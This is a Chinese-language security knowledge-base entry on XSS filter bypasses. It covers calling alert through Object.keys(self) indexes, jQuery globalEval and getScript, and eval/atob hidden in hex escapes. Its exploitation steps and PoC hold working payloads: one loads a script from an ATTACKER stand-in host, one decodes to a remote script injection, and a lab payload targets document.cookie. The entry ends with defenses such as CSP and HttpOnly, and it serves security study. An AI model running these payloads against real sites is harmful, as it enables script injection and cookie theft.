---
id: web-generic-xss-js-no-function-name-object-keys-self-index-jquery-globaleval-getscript
title: XSS 过滤器禁函数名字面量时的调用替换：Object.keys(self)[i] 按索引调用 alert（for..in+正则找索引）、self['$']['globalEval']/getScript、eval+atob 动态插脚本
type: scenario
domain: web
path: web/generic/xss
technique: xss-filter-no-function-name-object-keys-self-jquery-eval-atob
tags:
- xss
- waf-bypass
- javascript
- object-keys
- jquery
- globalEval
- getscript
- atob
- eval
- hex-escape
- blacklist
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T21:04:56+08:00'
  notes: 已对照原文与图10-17核对：self[$"]["globalEval"]/getScript pass 表与 getScript 返回 jqXHR、Object.keys(self)[5]="alert"、for..in 列全局函数、正则 /^a[rel]+$t$/ 动态找索引、图17 lab solved 载荷（a=function...self[Object.keys(self)[a()]](document.cookie)）；未复跑。
url: /docs/web/generic/xss/web-generic-xss-js-no-function-name-object-keys-self-index-jquery-globaleval-getscript/
draft: false
kb_aliases:
- Object.keys(self) 调用 alert
- 按索引调用全局函数
- self["$"]["globalEval"]
- jQuery getScript 加载外域脚本
- eval atob 十六进制转义
- 无函数名 XSS 绕过
---

## 一句话结论

在 JS XSS 过滤场景里，即使函数名与关键字（`alert`、`eval`、`document.cookie`、`<script`、`src=`、`http://` 等）都被封，也有三类调用替换：① `Object.keys(self)` 返回全局属性名数组，`self[Object.keys(self)[5]]("foo")` 用索引取到 `alert` 再调用，源码不出现函数名字面量；索引随浏览器/文档变化时，用 `for(i in self)` 遍历 + 正则 `/^a[rel]+t$/` 现场找索引（`self[Object.keys(self)[a()]]("foo")`）。② 页面有 jQuery 时 `self["$"]["globalEval"]("alert(1)")` 直接执行字符串、`self["$"]["getScript"]("https://.../my.js")` 以 GET 加载并全局执行外部脚本。③ `self["\x65\x76\x61\x6c"](self["\x61\x74\x6f\x62"]("<base64>"))`：十六进制转义藏 eval/atob，base64 解出一段动态创建 `<script src=...>` 的脚本，避开 `<script`/`src=`/`http://` 模式检测。

## 原理

- **Object.keys 索引调用**：`Object.keys(obj)` 返回对象自身可枚举属性名数组，顺序与普通 for-in 相同。`self`/window 上挂着大量函数，`Object.keys(self)` 在原文浏览器里 `[5]` 是 `"alert"`（0 close、1 stop、2 focus、3 blur、4 open、5 alert、6 confirm、7 prompt、8 print…）；`self[Object.keys(self)[5]]("foo")` 等价 `alert("foo")`，且源码没有 "alert" 字面量。
- **索引不稳定的处理**：不同浏览器/文档里索引会变。用 `for(i in self)` 遍历并 `typeof self[i] === "function"` 可列出全部全局函数；也可写函数 `a=()=>{c=0;for(i in self){if(/^a[rel]+t$/.test(i)){return c}c++}}`，用正则 `/^a[rel]+t$/`（避开 alert 字面量）匹配属性名，返回计数索引 c，再 `self[Object.keys(self)[a()]]("foo")` 调用。
- **jQuery 入口**：`self["$"]["globalEval"](code)` 走 jQuery 的全局脚本执行（内部 eval/Function），可直接执行字符串；`self["$"]["getScript"](url)` 发 GET 请求加载 JS 并在全局上下文执行（返回 jqXHR 对象）。两者不需要自己拼 `<script>`/`src` 标签，也绕开对标签模式的过滤。
- **eval + atob 动态插脚本**：`self["\x65\x76\x61\x6c"]` 即转义后的 eval、`self["\x61\x74\x6f\x62"]` 即 atob；把一段脚本 base64 编码后传入：`self["\x65\x76\x61\x6c"](self["\x61\x74\x6f\x62"]("<base64 …>"))`。原文 base64 解出的是 `document.createElement('script')`、`setAttribute('src','http://example.com/my.js')`、`head.appendChild(script)` 的代码——最终页面出现 `<script type="text/javascript" src="http://example.com/my.js"></script>` 并尝试加载。源码里不出现 eval、`<script`、`src=`、`http://` 等可识别模式。
- **为什么成立**：黑名单只封字面量；函数是全局对象的属性，可按索引/描述性正则取得；执行入口不止 eval（jQuery globalEval/getScript）；字符串可由 base64/hex 在运行时还原。

## 触发条件

- 用户输入可注入 JS 字符串/代码上下文，过滤器封禁函数名、关键字或 HTML 标签模式（alert、eval、document.cookie、`<script`、`src=`、`http://` 等）。
- 页面加载了 jQuery（`$` 挂全局）时可用 jQuery 变体；无 jQuery 时用 Object.keys / eval+atob 变体。
- 目标浏览器具备 Window 全局函数与 atob/eval；允许加载外域脚本（getScript / 动态 script 变体）或可执行字符串。
- 可闭合当前字符串上下文。

## 利用步骤

1. 确认注入上下文可执行 JS（闭合字符串 `';`）。
2. Object.keys 索引法：控制台先看 `Object.keys(self)` 顺序（原文 [5]="alert"）；payload `asd';self[Object.keys(self)[5]](document.cookie)//`；索引不稳定则内嵌 `a=()=>{c=0;for(i in self){if(/^a[rel]+t$/.test(i)){return c}c++}};self[Object.keys(self)[a()]](document.cookie)`。
3. jQuery 法：`asd';self["$"]["globalEval"]("alert(1)")//` 或 `self["$"]["getScript"]("https://ATTACKER/my.js")//`（外域脚本全局执行）。
4. eval+atob 法：本地把创建 `<script src=外部JS>` 的代码 base64 编码；payload `self["\x65\x76\x61\x6c"](self["\x61\x74\x6f\x62"]("<base64>"))`；页面插入 script 并加载远程 JS。
5. 最终把 alert(1)/document.cookie 换成实际 cookie 外带逻辑。

## PoC

```js
// Object.keys 索引调用
Object.keys(self)[5]                       // "alert"
self[Object.keys(self)[5]]("foo")          // alert("foo")

// 动态找索引（正则避开 alert 字面量）
a=()=>{c=0;for(i in self){if(/^a[rel]+t$/.test(i)){return c}c++}}
self[Object.keys(self)[a()]]("foo")

// jQuery
self["$"]["globalEval"]("alert(1)")
self["$"]["getScript"]("https://ATTACKER/my.js")

// eval + atob：十六进制藏 eval/atob，base64 解出动态加载外部脚本
self["\x65\x76\x61\x6c"](self["\x61\x74\x6f\x62"]("dmFyIHM9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgnc2NyaXB0Jyk7cy5zcmM9J2h0dHA6Ly9leGFtcGxlLmNvbS9teS5qcyc7ZG9jdW1lbnQuaGVhZC5hcHBlbmRDaGlsZChzKQ=="))
```

（推过靶场的载荷：`asd';a=function (){c=0;for(i in self){if(/^a[rel]+t$/.test(i)){return c}c++}};self[Object.keys(self)[a()]](document.cookie)//`）

## 变体与关联

- 全局对象/方括号/注释/拼接/hex 的基础绕过见 [[web-generic-xss-js-global-object-bracket-property-comment-concat-bypass]]。
- JS 关键字字符串构造（服务端 eval / WAF）见 [[web-nodejs-js-keyword-regex-string-construction-bypass]]；XSS WAF 运行时函数名构造向量见 [[web-generic-xss-runtime-function-name-construction-vectors]]；eval 黑名单与长度限制绕过见 [[web-generic-xss-eval-blacklist-length-filter-bypass]]。
- 变体：`self` 可换 window/top/frames；Object.keys 法可换 for-in+函数检测找索引；globalEval/getScript 依赖 jQuery 且受 CSP（'unsafe-eval'、script-src）约束；CSP 紧时可改走外部 script 白名单域加载自控脚本。

## 检测与防御

- 根因：用户输入不要进入 JS 代码/字符串——`json_encode`+正确引用上下文，或 data- 属性+模板传值；HTML 输出做上下文编码。
- 部署 CSP：script-src 禁 inline/unsafe-eval/任意外域；cookie 设 HttpOnly。
- 黑名单仅辅助：对 `Object.keys(self)`、`self["$"]`、`globalEval`、`getScript`、长 `\xHH` 串、atob 大 base64 串等异常模式告警；结合 CSP 报告与 WAF 检测。
